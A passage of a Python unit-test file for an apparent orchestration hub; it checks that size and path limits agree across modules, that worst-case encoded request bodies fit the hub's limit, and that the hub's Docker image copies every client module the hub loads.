        self.assertEqual((staged_diff.DIFF_LIMIT, diffs.DIFF_LIMIT, reviewing.NOTES_LIMIT), (hub_limits.DIFF_LIMIT, hub_limits.DIFF_LIMIT, hub_limits.NOTES_LIMIT))
        self.assertEqual((diffs.DIFF_BODY_LIMIT, diffs.FILE_CAP, diffs.PATH_LIMIT, fields.PATH_LIMIT, permission_hook.PATH_LIMIT), (hub_limits.DIFF_BODY_LIMIT, hub_limits.FILE_CAP, *[hub_limits.PATH_LIMIT] * 3))
        self.assertEqual((staged_diff.WITHHELD, staged_diff.MASKED, staged_diff.MASK, staged_diff.UNSHOWN, diffs.NOTES), (WITHHELD, MASKED, MASK, hub_limits.UNSHOWN, ("", WITHHELD, MASKED, *hub_limits.UNSHOWN, hub_limits.GITLINK_NOTE)))
        self.assertEqual((staged_diff.SEALED_LIMIT, diffs.SEALED_LIMIT), (hub_limits.SEALED_LIMIT, hub_limits.SEALED_LIMIT))
        self.assertTrue(fields.PATH.fullmatch("/" + "p" * (hub_limits.PATH_LIMIT - 1)))
        self.assertFalse(fields.PATH.fullmatch("/" + "p" * hub_limits.PATH_LIMIT))

    def test_the_encoded_worst_case_body_without_a_diff_fits_the_hub_body_limit_non_ascii_included(self):
        chars = ("x", "\x01", "é", " ", "\U0001f600")
        widest = {ascii_only: max(chars, key=lambda char: len(json.dumps(char, ensure_ascii=ascii_only).encode("utf-8"))) for ascii_only in (True, False)}
        self.assertEqual((widest[True], widest[False]), ("\U0001f600", "\x01"))
        ask = {name: widest[True] * limit for name, limit in permission_hook.LIMITS.items()}
        self.assertLessEqual(len(permission_hook.encoded({**ask, "timeout": float(1 << 60)})), hub_limits.DIFF_BODY_LIMIT)
        wide, path = widest[False], "/" + widest[False] * (hub_limits.PATH_LIMIT - 1)
        arguments = {"repo": path, "worktree": path, "branch": "b" * 255, "tree": "0" * 64, "title": wide * 200, "page": path, "notes": wide * hub_limits.NOTES_LIMIT,
                     "gate": "pass", "score": wide * reviewing.SCORE_LIMIT, "agent": wide * 200}
        self.assertLessEqual(len(approval.review_body(arguments)), hub_limits.DIFF_BODY_LIMIT)
        patch = "+" + widest[True] * (hub_limits.DIFF_LIMIT // 4 - 2)
        self.assertLessEqual(len(json.dumps(patch, ensure_ascii=False).encode("utf-8")), hub_limits.DIFF_LIMIT)
        self.assertGreater(len(permission_hook.encoded({"diff": [{"patch": patch}]})), hub_limits.DIFF_BODY_LIMIT)

    def test_client_module_calls_are_found_bare_and_as_attributes(self):
        found = client_calls(ast.parse('signed.client_module("a", {})\nclient_module("b", {})\nother("c")\nx.other("d")'))
        self.assertEqual([node.args[0].value for node in found], ["a", "b"])

    def test_the_hub_image_copies_every_client_module_the_hub_loads(self):
        trees = [ast.parse(path.read_text(encoding="utf-8")) for path in sorted((HUB / "kvb_orchestrator").glob("*.py"))]
        calls = [node for tree in trees for node in client_calls(tree)]
        self.assertTrue(all(node.args and isinstance(node.args[0], ast.Constant) for node in calls))
        loaded = {f"{node.args[0].value}.py" for node in calls}
        copies = [line.split()[1:] for line in (HUB / "Dockerfile").read_text(encoding="utf-8").splitlines() if line.startswith("COPY ")]
        copied = {Path(source).name for words in copies if words[-1] == "/app/client/" for source in words[:-1]}
        self.assertLessEqual({"hub_limits.py", "queue_live.py"}, loaded)
        self.assertLessEqual(loaded, copied)


if __name__ == "__main__":
    unittest.main()
